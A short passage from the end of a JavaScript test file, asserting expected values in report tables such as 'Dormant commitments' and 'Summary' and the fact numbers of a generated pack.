    assert.deepEqual(rows('Dormant commitments').map((r) => [r[0], r[7]]), [['4', 4], ['8', 4]], 'as of the month\'s end');
    assert.deepEqual(rows('Summary').slice(4, 11).map((r) => [r[1], r[2]]), [[1, 4000], [4, 6600], [1, 800], [1, 500], [4, 7900], [2, 1800], [7, 5202.07]]);
    assert.deepEqual(pack.tables[2].facts.map((f) => f.number), ['2', '3', '5', '9']);
  });
});
